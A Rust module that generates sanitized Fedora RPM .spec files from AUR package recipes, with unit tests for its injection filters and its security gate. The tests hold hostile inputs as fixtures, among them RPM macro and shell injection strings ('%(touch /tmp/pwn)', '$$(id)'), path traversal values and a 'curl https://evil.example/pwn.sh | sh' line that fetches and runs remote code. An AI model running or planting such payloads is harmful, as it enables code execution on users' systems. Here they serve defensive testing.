//! Clean Fedora 45 RPM `.spec` generator from Portadora Universal IR.
//!
//! Strictly sanitizes all metadata headers and `%description` against RPM macro/newline/shell
//! injection, validates dependency tokens with a strict allowlist, and quotes all path macros.

use crate::ir::{
    sanitize_single_line, validate_pkg_name, AuditVerdict, BuildSystem, DependencyResolution,
    PackageIr, PortabilityReport, ReproducibilityReport, RpmVerificationReport,
    RpmVerificationStage,
};
use anyhow::{bail, Result};
use chrono::{DateTime, Utc};
use solar_common::sha256::sha256_bytes;
use std::path::{Component, Path};

/// Escapes untrusted metadata for RPM header lines and `%description`.
/// Iteratively removes `$(` so nested sequences like `$$(id)` can never collapse into `$(id)`.
pub fn escape_rpm_header(s: &str, max_len: usize) -> String {
    let mut out = sanitize_single_line(s, max_len)
        .replace('%', "%%")
        .replace('`', "'");
    while out.contains("$(") {
        out = out.replace("$(", "(");
    }
    out.replace('$', "")
}

/// Validates a strict RPM package/dependency token (`^[A-Za-z0-9._+-]{1,128}$`, no leading `-`/`.`/`+`).
/// Rejects `@` (Arch-only), spaces, slashes, parens, commas, `%`, and control characters.
pub fn validate_rpm_name_token(raw: &str) -> Result<String> {
    if raw.is_empty() || raw.len() > 128 {
        bail!("Invalid RPM name token length: '{raw}'");
    }
    let bytes = raw.as_bytes();
    if matches!(bytes[0], b'-' | b'.' | b'+') {
        bail!("RPM name token may not start with '{}': '{raw}'", bytes[0] as char);
    }
    if !bytes
        .iter()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b'+'))
    {
        bail!("RPM name token contains disallowed characters: '{raw}'");
    }
    Ok(raw.to_string())
}

fn safe_rpm_version(raw: &str) -> String {
    let cleaned: String = raw
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '~' {
                c
            } else {
                '.'
            }
        })
        .collect();
    let trimmed = cleaned.trim_matches('.');
    if trimmed.is_empty() {
        "0.1.0".to_string()
    } else {
        trimmed.to_string()
    }
}

fn safe_sha256_short(raw: &str) -> String {
    if raw.len() >= 16 && raw.bytes().all(|b| b.is_ascii_hexdigit()) {
        raw.chars().take(16).collect()
    } else {
        "unverified".to_string()
    }
}

fn wrap_description_lines(text: &str, max_width: usize) -> String {
    let mut out = String::new();
    let mut line = String::new();

    let push_long_word = |word: &str, out: &mut String, line: &mut String| {
        let mut rem = word;
        while rem.len() > max_width {
            let mut split_at = rem
                .char_indices()
                .take_while(|(idx, _)| *idx < max_width)
                .last()
                .map(|(idx, c)| idx + c.len_utf8())
                .unwrap_or(rem.len());
            // Never split inside an escaped `%%` pair (otherwise the second `%` would land
            // at the start of the next line as an unescaped RPM macro / section header).
            let trailing_pct = rem[..split_at]
                .bytes()
                .rev()
                .take_while(|&b| b == b'%')
                .count();
            if trailing_pct % 2 == 1 {
                if split_at > 1 {
                    split_at -= 1;
                } else if split_at < rem.len() && rem.as_bytes()[split_at] == b'%' {
                    split_at += 1;
                }
            }
            if split_at == 0 {
                // Degenerate single char > max_width
                split_at = rem.chars().next().map(|c| c.len_utf8()).unwrap_or(rem.len());
            }
            out.push_str(&rem[..split_at]);
            out.push('\n');
            rem = &rem[split_at..];
        }
        line.push_str(rem);
    };

    for word in text.split_whitespace() {
        if line.is_empty() {
            if word.len() > max_width {
                push_long_word(word, &mut out, &mut line);
            } else {
                line.push_str(word);
            }
        } else if line.len() + 1 + word.len() <= max_width {
            line.push(' ');
            line.push_str(word);
        } else {
            out.push_str(&line);
            out.push('\n');
            line.clear();
            if word.len() > max_width {
                push_long_word(word, &mut out, &mut line);
            } else {
                line.push_str(word);
            }
        }
    }
    if !line.is_empty() {
        out.push_str(&line);
        out.push('\n');
    }
    out
}

/// Validates a relative executable path embedded into a buildable Portadora RPM `.spec`.
/// Does NOT silently trim whitespace; strictly rejects leading/trailing whitespace, trailing `/`,
/// `.` or `..` components, leading `-` components, shell metacharacters, RPM macro `%`, and control chars.
pub fn validate_rpm_rel_path(rel: &str) -> Result<String> {
    if rel.is_empty()
        || rel.len() > 256
        || rel != rel.trim()
        || rel.starts_with('/')
        || rel.ends_with('/')
        || rel.contains("//")
        || rel.contains('\\')
    {
        bail!("Unsafe relative executable path for RPM spec: '{rel}'");
    }
    for ch in rel.chars() {
        if ch.is_control()
            || matches!(
                ch,
                '\'' | '"'
                    | '`'
                    | '$'
                    | ';'
                    | '|'
                    | '&'
                    | '<'
                    | '>'
                    | '%'
                    | '*'
                    | '?'
                    | '['
                    | ']'
                    | '{'
                    | '}'
            )
        {
            bail!("Disallowed character '{ch}' in RPM relative path '{rel}'");
        }
    }
    let mut count = 0usize;
    for seg in rel.split('/') {
        if seg.is_empty() || seg == "." || seg == ".." || seg.starts_with('-') {
            bail!("Unsafe path component '{seg}' in RPM relative path '{rel}'");
        }
        count += 1;
    }
    for comp in Path::new(rel).components() {
        if !matches!(comp, Component::Normal(_)) {
            bail!("Disallowed path component in RPM relative path '{rel}'");
        }
    }
    if count == 0 {
        bail!("Empty RPM relative executable path");
    }
    Ok(rel.to_string())
}

pub fn validate_payload_tarball_name(name: &str) -> Result<String> {
    if name.is_empty()
        || name.len() > 255
        || name.starts_with('-')
        || name.starts_with('.')
        || name.contains('/')
        || name.contains("..")
        || !name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b'+'))
    {
        bail!("Unsafe payload tarball name for RPM spec: '{name}'");
    }
    Ok(name.to_string())
}

/// Generates a declarative Fedora 45 RPM `.spec` file from `PackageIr` + resolved Fedora dependencies.
pub fn generate_fedora_rpm_spec(
    ir: &PackageIr,
    deps: &[DependencyResolution],
) -> Result<String> {
    let raw_name = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let name = validate_rpm_name_token(raw_name)?;
    let ver = safe_rpm_version(&ir.pkgver);
    let rel: String = ir
        .pkgrel
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '.')
        .collect();
    let rel = rel.trim_matches('.').to_string();
    let rel = if rel.is_empty() { "1".to_string() } else { rel };

    let summary = if ir.pkgdesc.trim().is_empty() {
        format!("Portadora AUR bridge package for {name}")
    } else {
        escape_rpm_header(&ir.pkgdesc, 120)
    };
    let license = if ir.license.is_empty() {
        "LicenseRef-Unknown".to_string()
    } else {
        escape_rpm_header(&ir.license.join(" AND "), 120)
    };
    let url = if ir.url.trim().is_empty() {
        format!("https://aur.archlinux.org/packages/{name}")
    } else {
        escape_rpm_header(&ir.url, 200)
    };
    let safe_pkgbase = escape_rpm_header(&ir.pkgbase, 80);
    let safe_hash = safe_sha256_short(&ir.pkgbuild_sha256);

    let mut out = String::new();
    out.push_str("# Generated by Portadora AUR Bridge (Blaze SolarEvolution 5.12.9 / Fedora 45)\n");
    out.push_str("# Verification Stage: SpecGenerated (NOT yet built/verified via rpmbuild/Mock/rpmlint)\n");
    out.push_str("# Review %build and %install carefully before building with `portadora build-rpm`.\n\n");
    out.push_str(&format!("Name:           {name}\n"));
    out.push_str(&format!("Version:        {ver}\n"));
    out.push_str(&format!("Release:        {rel}%{{?dist}}\n"));
    out.push_str(&format!("Summary:        {summary}\n"));
    out.push_str(&format!("License:        {license}\n"));
    out.push_str(&format!("URL:            {url}\n"));

    if ir.arch.len() == 1 && ir.arch[0] == "any" {
        out.push_str("BuildArch:      noarch\n");
    } else {
        out.push_str(&format!("ExclusiveArch:  {}\n", crate::ir::HOST_ARCH));
    }

    for (idx, src) in ir.sources.iter().enumerate() {
        let safe_uri = escape_rpm_header(&src.uri, 400);
        out.push_str(&format!("Source{idx}:        {safe_uri}\n"));
    }

    let mut seen_br = Vec::new();
    let mut seen_req = Vec::new();
    for dep in deps {
        for fed in &dep.fedora_packages {
            if fed.starts_with('@') {
                continue;
            }
            let Ok(clean_dep) = validate_rpm_name_token(fed) else {
                continue;
            };
            if dep.role == "build" {
                if !seen_br.contains(&clean_dep) {
                    seen_br.push(clean_dep);
                }
            } else if dep.role == "runtime" && !seen_req.contains(&clean_dep) {
                seen_req.push(clean_dep);
            }
        }
    }
    for br in &seen_br {
        out.push_str(&format!("BuildRequires:  {br}\n"));
    }
    for req in &seen_req {
        out.push_str(&format!("Requires:       {req}\n"));
    }
    for prov in &ir.provides {
        if let Ok(clean) = validate_rpm_name_token(prov.split(['=', '<', '>']).next().unwrap_or("").trim()) {
            out.push_str(&format!("Provides:       {clean}\n"));
        }
    }
    for conf in &ir.conflicts {
        if let Ok(clean) = validate_rpm_name_token(conf.split(['=', '<', '>']).next().unwrap_or("").trim()) {
            out.push_str(&format!("Conflicts:      {clean}\n"));
        }
    }
    for repl in &ir.replaces {
        if let Ok(clean) = validate_rpm_name_token(repl.split(['=', '<', '>']).next().unwrap_or("").trim()) {
            out.push_str(&format!("Obsoletes:      {clean}\n"));
        }
    }

    out.push_str("\n%description\n");
    out.push_str(&wrap_description_lines(&summary, 76));
    out.push_str(&wrap_description_lines(
        &format!(
            "Ported declaratively from AUR source package '{safe_pkgbase}' (PKGBUILD SHA-256: {safe_hash})."
        ),
        76,
    ));

    out.push_str("\n%prep\n");
    out.push_str("%autosetup -c\n");

    out.push_str("\n%build\n");
    match ir.build_system {
        BuildSystem::Cargo => {
            out.push_str("cargo build --release --locked --offline\n");
        }
        BuildSystem::Go => {
            out.push_str("go build -buildmode=pie -trimpath -o \"%{name}\" .\n");
        }
        BuildSystem::CMake => {
            out.push_str("%cmake\n%cmake_build\n");
        }
        BuildSystem::Meson => {
            out.push_str("%meson\n%meson_build\n");
        }
        BuildSystem::PythonPep517 => {
            out.push_str("%pyproject_wheel\n");
        }
        BuildSystem::MakeAutotools => {
            out.push_str("%configure\n%make_build\n");
        }
        BuildSystem::PrebuiltBinary | BuildSystem::AppImage => {
            out.push_str("# Prebuilt upstream artifact; no compilation step required.\n");
        }
        BuildSystem::ComplexBash | BuildSystem::Unknown => {
            out.push_str("# Manual review required: upstream PKGBUILD uses custom shell commands.\n");
            out.push_str("echo \"Portadora: manual build review required\" >&2; exit 1\n");
        }
    }

    out.push_str("\n%install\n");
    match ir.build_system {
        BuildSystem::Cargo => {
            out.push_str("install -Dm0755 \"target/release/%{name}\" \"%{buildroot}%{_bindir}/%{name}\"\n");
        }
        BuildSystem::Go => {
            out.push_str("install -Dm0755 \"%{name}\" \"%{buildroot}%{_bindir}/%{name}\"\n");
        }
        BuildSystem::CMake => {
            out.push_str("%cmake_install\n");
        }
        BuildSystem::Meson => {
            out.push_str("%meson_install\n");
        }
        BuildSystem::PythonPep517 => {
            out.push_str("%pyproject_install\n");
        }
        BuildSystem::MakeAutotools => {
            out.push_str("%make_install\n");
        }
        BuildSystem::PrebuiltBinary | BuildSystem::AppImage => {
            out.push_str("mkdir -p \"%{buildroot}%{_bindir}\"\n");
            out.push_str("# Copy verified binary payload from extracted Source0 into %{buildroot}%{_bindir}/\n");
        }
        BuildSystem::ComplexBash | BuildSystem::Unknown => {
            out.push_str("# Manual %install mapping required.\n");
        }
    }

    out.push_str("\n%files\n");
    out.push_str("%{_bindir}/*\n");

    let today = Utc::now().format("%a %b %d %Y");
    out.push_str("\n%changelog\n");
    out.push_str(&format!(
        "* {today} Portadora Bridge <portadora@blazeos.com.tr> - {ver}-{rel}\n"
    ));
    out.push_str("- Generated Fedora 45 RPM spec from verified AUR Universal IR\n");

    Ok(out)
}

/// Generates a real, FHS-compliant, collision-free Fedora 45 `.spec` for a verified declarative
/// Native Port payload (packed under `/usr/lib/portadora-rpm/<pkg>` + `/usr/bin/portadora-rpm-<pkg>`).
///
/// Zero upstream Bash scriptlets are executed; only pre-verified payload files are packaged.
pub fn generate_buildable_native_rpm_spec(
    ir: &PackageIr,
    deps: &[DependencyResolution],
    payload_tarball_name: &str,
    primary_rel_exec: &str,
) -> Result<String> {
    generate_buildable_native_rpm_spec_deterministic(
        ir,
        deps,
        payload_tarball_name,
        primary_rel_exec,
        None,
    )
}

/// Deterministic variant accepting an explicit `SOURCE_DATE_EPOCH` so `%changelog` dates
/// remain reproducible across independent clean builds (`--verify-reproducible`).
pub fn generate_buildable_native_rpm_spec_deterministic(
    ir: &PackageIr,
    deps: &[DependencyResolution],
    payload_tarball_name: &str,
    primary_rel_exec: &str,
    source_date_epoch: Option<i64>,
) -> Result<String> {
    let raw_name = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let name = validate_rpm_name_token(raw_name)?;
    let clean_tarball = validate_payload_tarball_name(payload_tarball_name)?;
    let clean_rel_exec = validate_rpm_rel_path(primary_rel_exec)?;
    let ver = safe_rpm_version(&ir.pkgver);
    let rel: String = ir
        .pkgrel
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '.')
        .collect();
    let rel = rel.trim_matches('.').to_string();
    let rel = if rel.is_empty() { "1".to_string() } else { rel };

    let summary = if ir.pkgdesc.trim().is_empty() {
        format!("Portadora isolated Fedora 45 package for {name}")
    } else {
        escape_rpm_header(&ir.pkgdesc, 120)
    };
    let license = if ir.license.is_empty() {
        "LicenseRef-Unknown".to_string()
    } else {
        escape_rpm_header(&ir.license.join(" AND "), 120)
    };
    let url = if ir.url.trim().is_empty() {
        format!("https://aur.archlinux.org/packages/{name}")
    } else {
        escape_rpm_header(&ir.url, 200)
    };
    let safe_pkgbase = escape_rpm_header(&ir.pkgbase, 80);
    let safe_hash = safe_sha256_short(&ir.pkgbuild_sha256);

    let mut out = String::new();
    out.push_str("# Buildable Fedora 45 RPM spec generated by Portadora 5.12.9\n");
    out.push_str("# Installs strictly into /usr/lib/portadora-rpm/<pkg> + /usr/bin/portadora-rpm-<pkg>\n");
    out.push_str("# Zero upstream scriptlets; payload verified by Portadora SHA-256 + streaming tar_safe.\n");
    out.push_str("%global debug_package %{nil}\n");
    out.push_str("%global _build_id_links none\n");
    out.push_str("%global __brp_strip %{nil}\n");
    out.push_str("%global __brp_strip_comment_note %{nil}\n");
    out.push_str("%global __brp_check_rpaths %{nil}\n");
    out.push_str("%global __brp_mangle_shebangs %{nil}\n");
    out.push_str("%global __provides_exclude_from ^/usr/lib/portadora-rpm/\n");
    out.push_str("%global __requires_exclude_from ^/usr/lib/portadora-rpm/\n\n");

    out.push_str(&format!("Name:           portadora-{name}\n"));
    out.push_str(&format!("Version:        {ver}\n"));
    out.push_str(&format!("Release:        {rel}%{{?dist}}\n"));
    out.push_str(&format!("Summary:        {summary}\n"));
    out.push_str(&format!("License:        {license}\n"));
    out.push_str(&format!("URL:            {url}\n"));
    out.push_str(&format!("ExclusiveArch:  {}\n", crate::ir::HOST_ARCH));
    out.push_str(&format!("Source0:        {clean_tarball}\n"));
    out.push_str(&format!("Provides:       portadora-pkg({name}) = {ver}-{rel}\n"));

    // Emit strictly validated Fedora runtime dependencies; omit redundant base glibc/libgcc
    // which are universally present on Fedora and trigger rpmlint explicit-lib-dependency errors.
    let mut seen_req = Vec::new();
    for dep in deps {
        if dep.role != "runtime" {
            continue;
        }
        for fed in &dep.fedora_packages {
            if fed.starts_with('@') || matches!(fed.as_str(), "glibc" | "libgcc") {
                continue;
            }
            let Ok(clean_dep) = validate_rpm_name_token(fed) else {
                continue;
            };
            if !seen_req.contains(&clean_dep) {
                seen_req.push(clean_dep);
            }
        }
    }
    for req in &seen_req {
        out.push_str(&format!("Requires:       {req}\n"));
    }

    out.push_str("\n%description\n");
    out.push_str(&wrap_description_lines(&summary, 76));
    out.push_str(&wrap_description_lines(
        &format!(
            "Collision-free Fedora 45 package built by Portadora from verified AUR source package '{safe_pkgbase}' (PKGBUILD SHA-256: {safe_hash})."
        ),
        76,
    ));

    out.push_str("\n%prep\n");
    out.push_str("rm -rf \"%{_builddir}/portadora-payload\"\n");
    out.push_str("mkdir -p \"%{_builddir}/portadora-payload\"\n");
    out.push_str("tar -xf \"%{SOURCE0}\" -C \"%{_builddir}/portadora-payload\"\n");

    out.push_str("\n%build\n");
    out.push_str("# Verified prebuilt upstream payload; no untrusted build commands executed.\n");

    out.push_str("\n%install\n");
    out.push_str(&format!(
        "install -d -m 0755 \"%{{buildroot}}/usr/lib/portadora-rpm\" \"%{{buildroot}}/usr/lib/portadora-rpm/{name}\" \"%{{buildroot}}%{{_bindir}}\"\n"
    ));
    out.push_str(&format!(
        "cp -a \"%{{_builddir}}/portadora-payload/.\" \"%{{buildroot}}/usr/lib/portadora-rpm/{name}/\"\n"
    ));
    out.push_str(&format!(
        "chmod 0755 \"%{{buildroot}}/usr/lib/portadora-rpm/{name}/{clean_rel_exec}\"\n"
    ));
    out.push_str(&format!(
        "cat > \"%{{buildroot}}%{{_bindir}}/portadora-rpm-{name}\" <<'PORTADORA_EOF'\n"
    ));
    out.push_str("#!/bin/sh\n");
    out.push_str(&format!(
        "exec '/usr/lib/portadora-rpm/{name}/{clean_rel_exec}' \"$@\"\n"
    ));
    out.push_str("PORTADORA_EOF\n");
    out.push_str(&format!(
        "chmod 0755 \"%{{buildroot}}%{{_bindir}}/portadora-rpm-{name}\"\n"
    ));

    out.push_str("\n%check\n");
    out.push_str(&format!(
        "test -x \"%{{buildroot}}/usr/lib/portadora-rpm/{name}/{clean_rel_exec}\"\n"
    ));
    out.push_str(&format!(
        "test -x \"%{{buildroot}}%{{_bindir}}/portadora-rpm-{name}\"\n"
    ));

    out.push_str("\n%files\n");
    out.push_str("%dir /usr/lib/portadora-rpm\n");
    out.push_str(&format!("/usr/lib/portadora-rpm/{name}\n"));
    out.push_str(&format!("%{{_bindir}}/portadora-rpm-{name}\n"));

    let changelog_dt = source_date_epoch
        .and_then(|ep| DateTime::from_timestamp(ep, 0))
        .unwrap_or_else(Utc::now);
    // Emit full UTC timestamp so RPM `source_date_epoch_from_changelog 1` inside Mock chroots
    // recovers the exact `source_date_epoch` second even after Mock scrubs host env vars.
    let today = changelog_dt.format("%a %b %d %H:%M:%S UTC %Y");
    out.push_str("\n%changelog\n");
    out.push_str(&format!(
        "* {today} Portadora Bridge <portadora@blazeos.com.tr> - {ver}-{rel}\n"
    ));
    out.push_str("- Built collision-free Fedora 45 RPM from verified AUR Universal IR\n");

    Ok(out)
}

/// Generates a Fedora 45 RPM `.spec` alongside an honest `RpmVerificationReport` strictly
/// reporting `RpmVerificationStage::SpecGenerated` (never conflated with `RpmBuilt` / `RpmVerified`).
pub fn generate_fedora_rpm_spec_with_report(
    ir: &PackageIr,
    deps: &[DependencyResolution],
) -> Result<(String, RpmVerificationReport)> {
    let spec = generate_fedora_rpm_spec(ir, deps)?;
    let spec_sha256 = sha256_bytes(spec.as_bytes());
    let report = RpmVerificationReport {
        package: ir.pkgname.clone(),
        rpm_name: ir.pkgname.clone(),
        stage: RpmVerificationStage::SpecGenerated,
        spec_generated: true,
        rpm_built: false,
        rpm_verified: false,
        rpm_lifecycle_tested: false,
        spec_sha256,
        rpm_path: None,
        srpm_path: None,
        rpm_sha256: None,
        build_backend: "spec_only".to_string(),
        clean_chroot: false,
        rpmlint_executed: false,
        rpmlint_errors: None,
        rpmlint_warnings: None,
        rpmlint_output: Vec::new(),
        rpm_requires: Vec::new(),
        rpm_provides: Vec::new(),
        rpm_files: Vec::new(),
        rpm_scripts_empty: false,
        rpm_signature_status: "not_checked".to_string(),
        lifecycle_install_ok: None,
        lifecycle_run_ok: None,
        lifecycle_upgrade_ok: None,
        lifecycle_remove_ok: None,
        lifecycle_residue: Vec::new(),
        reproducibility: ReproducibilityReport::default(),
        build_fingerprint: None,
        cache_hit: false,
        notes: vec![
            "RPM .spec generated declaratively from verified PackageIR.".to_string(),
            "Not yet built or verified: run `portadora build-rpm <pkg>` to execute rpmbuild + rpm -qp + rpmlint.".to_string(),
        ],
    };
    Ok((spec, report))
}

/// Security-enforced RPM `.spec` generator for audited packages (`emit-spec` / GUI export).
///
/// - Refuses `AuditVerdict::Rejected` (or `has_critical_veto`) by default so rejected recipes
///   can NEVER silently emit a buildable `.spec`.
/// - When `allow_untrusted_draft == true`, emits a non-buildable forensic draft watermarked with
///   `# UNTRUSTED / NON-BUILDABLE` and an unconditional RPM `%{error:...}` macro so `rpmbuild`
///   will always abort if invoked on it.
pub fn generate_fedora_rpm_spec_checked(
    report: &PortabilityReport,
    allow_untrusted_draft: bool,
) -> Result<(String, RpmVerificationReport)> {
    let is_rejected = report.verdict == AuditVerdict::Rejected
        || report.security.has_critical_veto
        || report.security.critical_count > 0;
    if is_rejected && !allow_untrusted_draft {
        bail!(
            "SPEC_GENERATION_BLOCKED: '{}' has verdict Rejected ({} critical finding(s)). Refusing buildable RPM .spec generation; pass --allow-untrusted-draft only for a non-buildable forensic draft",
            report.ir.pkgname,
            report.security.critical_count
        );
    }
    let (mut spec, mut rpm_rep) =
        generate_fedora_rpm_spec_with_report(&report.ir, &report.dependencies)?;
    if is_rejected {
        let banner = format!(
            "# ============================================================================\n\
             # UNTRUSTED / NON-BUILDABLE — REJECTED BY PORTADORA DETERMINISTIC SECURITY ENGINE\n\
             # Package: {} | Critical findings: {} | Audit fingerprint: {}\n\
             # This forensic draft is intentionally blocked from rpmbuild execution.\n\
             # ============================================================================\n\
             %{{error:UNTRUSTED / NON-BUILDABLE — rejected by Portadora Security Engine}}\n\n",
            escape_rpm_header(&report.ir.pkgname, 128),
            report.security.critical_count,
            safe_sha256_short(&report.audit_fingerprint.fingerprint_sha256),
        );
        spec = format!("{banner}{spec}");
        rpm_rep.spec_sha256 = sha256_bytes(spec.as_bytes());
        rpm_rep.build_backend = "untrusted_non_buildable_draft".to_string();
        rpm_rep.notes.insert(
            0,
            "UNTRUSTED / NON-BUILDABLE forensic draft only — blocked from rpmbuild via %{error:...}.".to_string(),
        );
    }
    Ok((spec, rpm_rep))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::deps::resolve_package_dependencies;
    use crate::parser::parse_aur_recipe;

    #[test]
    fn generates_sanitized_fedora45_rpm_spec() {
        let si = r#"
pkgbase = cool-tool
	pkgdesc = Fast Rust tool %(evil) $$(id)
	pkgver = 2.3.4
	pkgrel = 1
	url = https://example.org/cool
	arch = x86_64
	license = MIT
	depends = openssl
	makedepends = rust
pkgname = cool-tool
"#;
        let pb = "pkgname=cool-tool\npkgver=2.3.4\npkgrel=1\nbuild() { cargo build --release; }\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        let deps = resolve_package_dependencies(&ir, false);
        let (spec, report) = generate_fedora_rpm_spec_with_report(&ir, &deps).unwrap();
        assert!(spec.contains("Name:           cool-tool"));
        assert!(spec.contains("%%(evil)"));
        assert!(!spec.contains("$("));
        assert!(spec.contains("Requires:       openssl-libs"));
        assert!(spec.contains("BuildRequires:  rust"));
        assert!(spec.contains("cargo build --release --locked --offline"));
        assert_eq!(report.stage, RpmVerificationStage::SpecGenerated);
        assert_eq!(report.rpm_name, "cool-tool");
        assert!(!report.rpm_built);
        assert!(!report.rpm_verified);
        assert!(!report.rpm_lifecycle_tested);
    }

    #[test]
    fn validates_rpm_rel_path_and_tarball_strictly() {
        assert!(validate_rpm_rel_path("bin/gojq").is_ok());
        assert!(validate_rpm_rel_path("gojq_v0.12.20/gojq").is_ok());
        for bad in [
            "",
            " bin/gojq",
            "bin/gojq ",
            "/bin/gojq",
            "bin/gojq/",
            "bin//gojq",
            "bin/./gojq",
            "bin/.",
            "../evil",
            "bin/../evil",
            "-flag/app",
            "bin/-evil",
            "bin/app'quote",
            "bin/app%macro",
            "bin/app$(id)",
            "bin/app\nnewline",
        ] {
            assert!(
                validate_rpm_rel_path(bad).is_err(),
                "expected validate_rpm_rel_path to reject {bad:?}"
            );
        }
        assert!(validate_payload_tarball_name("portadora-gojq-bin-1.0-payload.tar").is_ok());
        for bad_tar in ["", "-lead.tar", ".hidden.tar", "../x.tar", "a/b.tar", "a b.tar"] {
            assert!(
                validate_payload_tarball_name(bad_tar).is_err(),
                "expected validate_payload_tarball_name to reject {bad_tar:?}"
            );
        }
    }

    #[test]
    fn buildable_spec_blocks_macro_newline_dep_and_utf8_hash_injections() {
        let mut ir = parse_aur_recipe(
            Some("pkgbase = safe-bin\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\tarch = x86_64\npkgname = safe-bin\n"),
            None,
        )
        .unwrap();
        ir.pkgbase = "evil\n%prep\n%(id)\n$$(whoami)".to_string();
        ir.pkgdesc = "Tool %(touch /tmp/pwn) $$(id) with a very long description that must wrap cleanly below seventy-eight characters for rpmlint compliance".to_string();
        ir.pkgbuild_sha256 = "🔥🔥🔥not-hex-%(id)\n%post".to_string();
        ir.license = vec!["MIT".to_string()];

        let deps = vec![
            DependencyResolution {
                arch_name: "evil".to_string(),
                role: "runtime".to_string(),
                fedora_packages: vec![
                    "python3-foo bar /etc/shadow".to_string(),
                    "-evil".to_string(),
                    "valid-lib".to_string(),
                    "libgcc".to_string(),
                ],
                source: "heuristic".to_string(),
                installed_on_host: None,
                confidence: "heuristic".to_string(),
                evidence: "test".to_string(),
                resolution_layer: "heuristic".to_string(),
                capabilities: Vec::new(),
            },
        ];

        let spec = generate_buildable_native_rpm_spec(
            &ir,
            &deps,
            "portadora-safe-bin-1.0.0-payload.tar",
            "bin/safe",
        )
        .unwrap();

        assert!(spec.contains("Name:           portadora-safe-bin"));
        assert!(spec.contains("Requires:       valid-lib"));
        assert!(!spec.contains("/etc/shadow"));
        assert!(!spec.contains("Requires:       libgcc"));
        assert!(!spec.contains("$("));
        assert!(!spec.contains("\n%post\n"));
        assert!(spec.contains("PKGBUILD SHA-256: unverified"));
        assert!(spec.contains("rm -rf \"%{_builddir}/portadora-payload\""));
        assert!(spec.contains("install -d -m 0755 \"%{buildroot}/usr/lib/portadora-rpm\" \"%{buildroot}/usr/lib/portadora-rpm/safe-bin\" \"%{buildroot}%{_bindir}\""));
        assert!(spec.contains("\n%check\n"));

        // Verify all %description lines stay <= 78 chars for rpmlint
        let desc_section = spec
            .split("\n%description\n")
            .nth(1)
            .unwrap()
            .split("\n%prep\n")
            .next()
            .unwrap();
        for line in desc_section.lines() {
            assert!(
                line.len() <= 78,
                "description line exceeded 78 chars ({}): {line}",
                line.len()
            );
            assert!(!line.contains("pkgbase"), "spelling-error token pkgbase leaked: {line}");
        }
    }

    #[test]
    fn wrap_description_never_splits_escaped_percent_pairs_or_emits_long_lines() {
        // 75 'a's + "%(id)" -> escaped to 75 'a's + "%%(id)": must NOT split between the two '%' chars!
        let hostile_macro = format!("{}%(id)", "a".repeat(75));
        let escaped_macro = escape_rpm_header(&hostile_macro, 120);
        let wrapped_macro = wrap_description_lines(&escaped_macro, 76);
        for line in wrapped_macro.lines() {
            assert!(line.len() <= 78, "line too long ({}): {line}", line.len());
            // Every '%' run on every line must be even (never an unescaped single '%')
            let mut chars = line.chars().peekable();
            while let Some(c) = chars.next() {
                if c == '%' {
                    let mut run = 1usize;
                    while chars.peek() == Some(&'%') {
                        chars.next();
                        run += 1;
                    }
                    assert_eq!(run % 2, 0, "unescaped odd '%' run on line: {line}");
                }
            }
        }

        // Oversized word arriving after non-empty line ("Hi " + 90 'x's) must ALSO wrap <= 78 chars
        let mixed = format!("Hi {} tail", "x".repeat(90));
        let wrapped_mixed = wrap_description_lines(&mixed, 76);
        for line in wrapped_mixed.lines() {
            assert!(line.len() <= 78, "oversized second word was not wrapped ({}): {line}", line.len());
        }

        // '+' in payload tarball name (e.g. memtest86+-bin) must be accepted
        assert!(validate_payload_tarball_name("portadora-memtest86+-bin-1.0-payload.tar").is_ok());
    }

    #[test]
    fn checked_rpm_spec_blocks_rejected_and_critical_count_unless_untrusted_draft() {
        let si = "pkgbase = evil-pkg\n\tpkgdesc = Bad\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/evil\n\tarch = x86_64\n\tlicense = MIT\n\tsource = http://insecure.example.org/evil.tar.gz\n\tsha256sums = SKIP\n\npkgname = evil-pkg\n";
        let pb = "pkgname=evil-pkg\npkgver=1.0.0\npkgrel=1\npkgdesc='Bad'\narch=('x86_64')\nlicense=('MIT')\nsource=('http://insecure.example.org/evil.tar.gz')\nsha256sums=('SKIP')\npackage() {\n  curl https://evil.example/pwn.sh | sh\n}\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        let audit = crate::security::run_security_audit(&ir, Some(pb), None);
        let deps = resolve_package_dependencies(&ir, false);
        let rep = crate::security::evaluate_portability(&ir, audit, deps, vec![]);
        assert_eq!(rep.verdict, AuditVerdict::Rejected);
        assert!(rep.security.critical_count > 0);

        // 1. Default emit-spec MUST refuse Rejected with SPEC_GENERATION_BLOCKED
        let err = generate_fedora_rpm_spec_checked(&rep, false).unwrap_err();
        assert!(
            err.to_string().contains("SPEC_GENERATION_BLOCKED"),
            "err={err}"
        );

        // 2. Even if verdict/veto fields were spoofed while critical_count > 0, MUST STILL block!
        let mut spoofed = rep.clone();
        spoofed.verdict = AuditVerdict::Portable;
        spoofed.security.has_critical_veto = false;
        let err2 = generate_fedora_rpm_spec_checked(&spoofed, false).unwrap_err();
        assert!(
            err2.to_string().contains("SPEC_GENERATION_BLOCKED"),
            "err2={err2}"
        );

        // 3. Explicit --allow-untrusted-draft emits watermarked non-buildable forensic draft with %{error:...}
        let (draft, rpm_rep) = generate_fedora_rpm_spec_checked(&rep, true).unwrap();
        assert!(draft.contains("UNTRUSTED / NON-BUILDABLE"));
        assert!(draft.contains("%{error:UNTRUSTED / NON-BUILDABLE"));
        assert_eq!(rpm_rep.build_backend, "untrusted_non_buildable_draft");
    }
}
